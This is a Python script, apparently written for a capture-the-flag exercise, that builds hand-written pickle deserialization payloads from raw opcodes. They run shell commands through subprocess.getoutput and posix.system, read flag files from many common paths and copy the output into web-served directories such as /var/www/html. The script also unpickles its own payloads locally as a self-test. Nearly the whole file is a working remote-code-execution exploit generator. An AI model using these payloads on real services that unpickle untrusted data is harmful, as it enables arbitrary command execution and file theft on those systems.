#!/usr/bin/env python3
"""Generate tiny hand-built pickle RCE gadgets.

The main gadget lab uses Python classes with __reduce__. This script emits raw
protocol-0 and protocol-2 pickle opcodes for a smaller no-eval payload set.
It intentionally runs local pickle self-tests, so run it only inside sandbox.
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import pickle
import shlex
import struct
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
OUT = HERE / "manual-minimal-gadget-output"
NONCE_PREFIX = "CDX04_VERIFY"
PROBE_FILE = HERE / "codex04_rce_probe.txt"


def p0_unicode(text: str) -> bytes:
    encoded = text.encode("raw-unicode-escape").replace(b"\n", b"\\u000a")
    return b"V" + encoded + b"\n"


def p0_reduce(module: str, name: str, arg: str) -> bytes:
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n(" + p0_unicode(arg) + b"tR."


def p2_binunicode(text: str) -> bytes:
    raw = text.encode("utf-8")
    return b"X" + struct.pack("<I", len(raw)) + raw


def p2_reduce(module: str, name: str, arg: str) -> bytes:
    return b"\x80\x02c" + module.encode() + b"\n" + name.encode() + b"\n" + p2_binunicode(arg) + b"\x85R."


def multi_write_shell(command: str) -> str:
    paths = [
        "codex04_rce_probe.txt",
        "./codex04_rce_probe.txt",
        "/tmp/codex04_rce_probe.txt",
        "/app/codex04_rce_probe.txt",
        "/app/static/codex04_rce_probe.txt",
        "/srv/codex04_rce_probe.txt",
        "/var/www/html/codex04_rce_probe.txt",
    ]
    path_words = " ".join(shlex.quote(path) for path in paths)
    return (
        "out=$({ " + command + "; } 2>&1); "
        "for p in " + path_words + "; do "
        "d=$(dirname \"$p\"); "
        "if [ -d \"$d\" ] && [ -w \"$d\" ]; then printf '%s\n' \"$out\" > \"$p\"; fi; "
        "done; "
        "printf '%s\n' \"$out\""
    )


def command_for(nonce: str, remote: bool) -> str:
    if not remote:
        return f"printf 'BEGIN_{nonce}\\nLOCAL_MINIMAL_PICKLE\\nEND_{nonce}\\n'"
    return (
        f"printf 'BEGIN_{nonce}\\n'; "
        "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* /data/flag /data/flag.txt /data/flag* /home/*/flag /home/*/flag.txt /home/*/flag* 2>/dev/null; "
        f"printf '\\nEND_{nonce}\\n'"
    )


def build_payloads(nonce: str, remote: bool) -> dict[str, bytes]:
    cmd = command_for(nonce, remote)
    write_cmd = multi_write_shell(cmd)
    specs = {
        "manual_noeval_flagonly_subprocess_getoutput": ("subprocess", "getoutput", cmd),
        "manual_noeval_flagonly_posix_system_multi_write": ("posix", "system", write_cmd),
    }
    out: dict[str, bytes] = {}
    for name, (module, func, arg) in specs.items():
        out[f"p0_{name}"] = p0_reduce(module, func, arg)
        out[f"p2_{name}"] = p2_reduce(module, func, arg)
    return out


def cleanup_probe() -> None:
    for path in [PROBE_FILE, Path("/tmp/codex04_rce_probe.txt")]:
        try:
            path.unlink()
        except OSError:
            pass


def probe_preview() -> str:
    chunks = []
    for path in [PROBE_FILE, Path("/tmp/codex04_rce_probe.txt")]:
        try:
            chunks.append(path.read_text(encoding="utf-8", errors="replace")[:1000])
        except OSError:
            pass
    return "\n".join(chunks)


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", default=f"{NONCE_PREFIX}_{time.strftime('%Y%m%d_%H%M%S')}_{os.getpid()}")
    args = parser.parse_args()

    out_dir = OUT / time.strftime("%Y%m%d-%H%M%S")
    local_dir = out_dir / "local_selftest"
    remote_dir = out_dir / "remote_flag"
    local_dir.mkdir(parents=True)
    remote_dir.mkdir()

    rows = []
    for mode, remote, mode_dir in [("local_selftest", False, local_dir), ("remote_flag", True, remote_dir)]:
        for name, payload in build_payloads(args.nonce, remote).items():
            pkl = mode_dir / f"{name}.pickle"
            b64 = mode_dir / f"{name}.b64.txt"
            pkl.write_bytes(payload)
            b64.write_bytes(base64.b64encode(payload))
            local_type = "not-executed"
            local_preview = ""
            nonce_seen = False
            if not remote:
                cleanup_probe()
                old_cwd = Path.cwd()
                os.chdir(HERE)
                try:
                    try:
                        obj = pickle.loads(payload)
                        local_type = type(obj).__name__
                        local_preview = repr(obj)[:1000]
                    except Exception as exc:
                        local_type = "exception:" + type(exc).__name__
                        local_preview = f"{type(exc).__name__}: {exc}"[:1000]
                finally:
                    os.chdir(old_cwd)
                file_text = probe_preview()
                if file_text:
                    local_preview += "\n" + file_text
                nonce_seen = args.nonce in local_preview
            rows.append(
                {
                    "name": f"{mode}/{name}",
                    "pickle_file": str(pkl.relative_to(HERE)),
                    "b64_file": str(b64.relative_to(HERE)),
                    "pickle_len": len(payload),
                    "local_type": local_type,
                    "local_nonce_seen": nonce_seen,
                    "local_preview": local_preview,
                    "note": "manual raw pickle opcodes; no builtins.eval",
                }
            )

    summary = {"nonce": args.nonce, "results": rows}
    (out_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = ["# minimal_pickle_gadget_builder", "", f"nonce: `{args.nonce}`", ""]
    for row in rows:
        lines.append(
            f"- `{row['name']}` len={row['pickle_len']} local_type={row['local_type']} "
            f"nonce_seen={row['local_nonce_seen']} pickle=`{row['pickle_file']}`"
        )
    (out_dir / "summary.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    ok = all(row["local_nonce_seen"] for row in rows if row["name"].startswith("local_selftest/"))
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
